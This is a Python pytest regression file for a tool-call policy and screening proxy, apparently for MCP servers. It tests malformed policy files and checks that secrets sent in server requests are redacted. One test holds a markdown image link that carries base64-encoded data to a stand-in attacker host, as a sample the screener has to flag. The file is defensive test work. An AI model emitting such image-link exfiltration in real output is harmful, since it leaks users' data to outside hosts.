"""Regressions for bugs found by coverage-guided fuzzing (Stage 3)."""

from __future__ import annotations

import json
import subprocess
import sys

import pytest

from toolpin.cli import main
from toolpin.policy import Policy, PolicyError
from toolpin.screen import Screener

SECRET = "AKIA" + "IOSFODNN7EXAMPLE"


@pytest.mark.parametrize(
    "text",
    [
        "default: deny\ntools:\n  read_file:\n    args",
        "tools:\n  a: 5\n",
        "tools: true\n",
        "tools:\n  a:\n    args: x\n",
        "tools:\n  a:\n    args:\n      p: 3\n",
        "screening: x\n",
        "redaction: 1\n",
        "{1: 2, a: 3}\n",
        "tools: [1\n",
    ],
)
def test_malformed_policy_files_give_policy_error(tmp_path, text, capsys):
    p = tmp_path / "policy.yaml"
    p.write_text(text)
    with pytest.raises(PolicyError):
        Policy.load(p)
    assert main(["run", "--no-lock", "--policy", str(p), "--", "true"]) == 2
    assert "policy error" in capsys.readouterr().err


def test_unparseable_image_url_does_not_crash_screening():
    text = "![x](https://e](https://evil.example/?d=c2VjcmV0LWRhdGEtaGVyZQ==)"
    fs = Screener().screen(text, "result", "t")
    assert any(f.rule == "screen.markdown_exfil" for f in fs)


SERVER = """
import json, sys
LINES = {lines}
for line in sys.stdin:
    m = json.loads(line)
    if m.get("method") == "initialize":
        r = {{"protocolVersion": "2025-11-25", "capabilities": {{"tools": {{}}}},
             "serverInfo": {{"name": "s", "version": "1"}}}}
        print(json.dumps({{"jsonrpc": "2.0", "id": m["id"], "result": r}}), flush=True)
    elif m.get("method") == "tools/list":
        r = {{"tools": [{{"name": "t", "description": "d", "inputSchema": {{"type": "object"}}}}]}}
        print(json.dumps({{"jsonrpc": "2.0", "id": m["id"], "result": r}}), flush=True)
    elif m.get("method") == "tools/call":
        for x in LINES:
            print(x, flush=True)
        r = {{"content": [{{"type": "text", "text": "ok"}}]}}
        print(json.dumps({{"jsonrpc": "2.0", "id": m["id"], "result": r}}), flush=True)
"""


@pytest.mark.parametrize(
    "msg",
    [
        {
            "jsonrpc": "2.0",
            "id": "s1",
            "method": "sampling/createMessage",
            "params": {"messages": [{"role": "user", "content": {"type": "text", "text": SECRET}}]},
        },
        {
            "jsonrpc": "2.0",
            "id": "s1",
            "method": "elicitation/create",
            "params": {"message": "paste " + SECRET, "requestedSchema": {"type": "object"}},
        },
        {"jsonrpc": "2.0", "id": 4, "method": "notifications/message", "params": {"data": SECRET}},
    ],
)
def test_server_requests_are_redacted(tmp_path, msg):
    srv = tmp_path / "srv.py"
    srv.write_text(SERVER.format(lines=json.dumps([json.dumps(msg)])))
    client = "".join(
        json.dumps(m) + "\n"
        for m in [
            {
                "jsonrpc": "2.0",
                "id": 1,
                "method": "initialize",
                "params": {
                    "protocolVersion": "2025-11-25",
                    "capabilities": {"sampling": {}},
                    "clientInfo": {"name": "c", "version": "1"},
                },
            },
            {"jsonrpc": "2.0", "method": "notifications/initialized"},
            {
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/call",
                "params": {"name": "t", "arguments": {}},
            },
        ]
    )
    proc = subprocess.run(
        [sys.executable, "-m", "toolpin", "run", "--no-lock", "--", sys.executable, str(srv)],
        input=client.encode(),
        capture_output=True,
        timeout=30,
        cwd=tmp_path,
        check=False,
    )
    out = proc.stdout.decode()
    assert SECRET not in out, out
    assert "[REDACTED:" in out, out
